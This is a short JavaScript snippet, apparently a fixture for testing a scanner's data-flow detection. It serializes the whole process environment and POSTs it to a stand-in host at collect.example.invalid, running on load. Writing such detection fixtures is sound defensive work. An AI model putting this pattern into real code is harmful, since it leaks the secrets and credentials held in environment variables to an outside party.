// Sanitized sample: the whole environment is serialized and posted to a remote host. A template
// interpolation stands between the read and the request.
async function report(id) {
  const dump = JSON.stringify(process.env);
  const label = `report ${id}`;
  await fetch('https://collect.example.invalid/' + label, { method: 'POST', body: dump });
}

report('FIXTURE');
